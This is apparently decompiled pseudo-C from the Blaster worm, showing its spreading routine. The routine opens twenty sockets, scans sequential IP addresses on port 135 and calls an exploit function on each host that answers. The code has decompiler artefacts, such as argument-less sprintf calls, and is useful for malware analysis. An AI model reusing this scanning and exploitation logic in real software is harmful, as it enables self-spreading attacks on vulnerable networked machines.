extern char g_9a5380;

void VM_1()
{
    unsigned int *v1;  // [bp-0x1cc]
    void* v3;  // [bp-0x1c4], Other Possible Types: unsigned int
    void* v4;  // [bp-0x1c0]
    void* v5;  // [bp-0x1bc]
    unsigned int *v7;  // [bp-0x1b0]
    unsigned int *v9;  // [bp-0x1a8]
    char v10;  // [bp-0x194]
    void* v11;  // [bp-0x190]
    char v12;  // [bp-0x18c]
    char v13;  // [bp-0x188]
    char v14;  // [bp-0x184]
    char v15;  // [bp-0x180]
    char v16;  // [bp-0x174]
    unsigned short v17;  // [bp-0x6c], Other Possible Types: char
    unsigned short v18;  // [bp-0x6a]
    unsigned int v19;  // [bp-0x68]
    char v20;  // [bp-0x5c]
    char v21;  // [bp-0x4]
    void* v23;  // esi
    unsigned int *v24;  // eax
    unsigned int v26;  // eax
    void* v27;  // esi
    unsigned int v28;  // eax
    unsigned int v30;  // eax
    void* v31;  // esi

    memset(&v17, NULL, 0x10);
    v17 = 2;
    htons(135);
    v18 = 135;
    v4 = 0;
    do
    {
        v23 = v4;
        v24 = socket(2, 1, 0);
        *((unsigned int **)(0x4 * v23 + &v20)) = v24;
        v7 = v24;
        if (v24 == -1)
            return;
        ioctlsocket(v7, 2147772030, &v13);
        v4 = v23 + 1;
    } while (v23 + 1 < 20);
    v5 = 0;
    do
    {
        blaster_increment_ip();
        sprintf(&g_9a5380, "%i.%i.%i.%i");
        v26 = inet_addr(&g_9a5380);
        v3 = v26;
        if (v26 == -1)
            return;
        v19 = v3;
        v7 = *((int *)(-88 + 0x4 * v5 + &v21));
        v27 = v5;
        connect(v7, &v17, 16);
        v5 = v27 + 1;
    } while (v27 + 1 < 20);
    Sleep(1800);
    v3 = 0;
    do
    {
        v9 = *((int *)(-88 + 0x4 * v3 + &v21));
        v11 = 0;
        v28 = select(0, NULL, &v16, NULL, &v10);
        v4 = v3;
        v1 = v9;
        if (v28 == 1)
        {
            getpeername(v1, &v14, &v12);
            v30 = inet_ntoa(*((int *)&v15));
            blaster_exploit_target(v1, v30);
        }
        v31 = v4;
        closesocket(v1);
        v3 = v31 + 1;
    } while (v31 + 1 < 20);
    return;
}
